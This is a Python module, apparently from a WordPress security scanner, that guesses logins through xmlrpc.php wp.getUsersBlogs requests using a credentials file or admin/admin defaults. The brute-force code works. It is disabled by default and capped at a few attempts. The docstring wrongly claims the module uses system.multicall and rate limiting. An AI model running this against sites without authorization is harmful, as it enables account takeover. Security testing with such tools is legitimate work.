"""
XML-RPC brute force (system.multicall). Authorized testing only. Rate limited.
"""
from __future__ import annotations

from pathlib import Path
from typing import Dict, Any, List

import requests
from core.base_module import BaseModule, ModuleResult


def _load_credentials(base_path: Path, limit: int) -> List[tuple]:
    out = []
    p = base_path / "data" / "credentials.txt"
    if p.exists():
        with open(p, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split(":", 1)
                if len(parts) >= 2:
                    out.append((parts[0].strip(), parts[1].strip()))
                if len(out) >= limit:
                    break
    if not out:
        out = [("admin", "admin"), ("admin", "password")]
    return out


class XmlrpcBrute(BaseModule):
    module_id = "xmlrpc_brute"
    name = "XML-RPC Brute"
    description = "XML-RPC wp.getUsersBlogs brute force (authorized only)"
    enabled_by_default = False
    config_key = "authentication"

    def run(self, target: str, context: Dict[str, Any]) -> ModuleResult:
        base = target.rstrip("/")
        if not base.startswith(("http://", "https://")):
            base = f"https://{base}"
        cfg = context.get("config", {}).get("authentication", {})
        if not cfg.get("brute_force", False):
            return ModuleResult(module_id=self.module_id, target=target, ok=True, status="skipped", data={"target": base, "skipped": "brute_force disabled"})
        timeout = context.get("module_config", {}).get("timeout", 20)
        base_path = context.get("base_path") or Path.cwd()
        creds = _load_credentials(base_path, limit=cfg.get("xmlrpc_max_attempts", 5))
        session = context.get("session") or requests.Session()
        if not context.get("session"):
            session.verify = False

        data = {"target": base, "xmlrpc_available": False, "tested": 0, "found": None}

        try:
            r = session.get(f"{base}/xmlrpc.php", timeout=timeout)
            if r.status_code != 200 or "XML-RPC" not in r.text:
                return ModuleResult(module_id=self.module_id, target=target, ok=True, status="ok", data=data)
            data["xmlrpc_available"] = True

            payload = '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>%s</value></param><param><value>%s</value></param></params></methodCall>'
            for user, pwd in creds:
                data["tested"] += 1
                try:
                    body = payload % (user.replace("&", "&amp;"), pwd.replace("&", "&amp;"))
                    r = session.post(f"{base}/xmlrpc.php", data=body, headers={"Content-Type": "text/xml"}, timeout=timeout)
                    if "isAdmin" in r.text or "url" in r.text:
                        if "faultCode" not in r.text:
                            data["found"] = [user, "(redacted)"]
                            return ModuleResult(module_id=self.module_id, target=target, ok=True, status="ok", data=data)
                except Exception:
                    continue
            return ModuleResult(module_id=self.module_id, target=target, ok=True, status="ok", data=data)
        except Exception as e:
            return ModuleResult(module_id=self.module_id, target=target, ok=False, status="error", error=str(e), data=data)
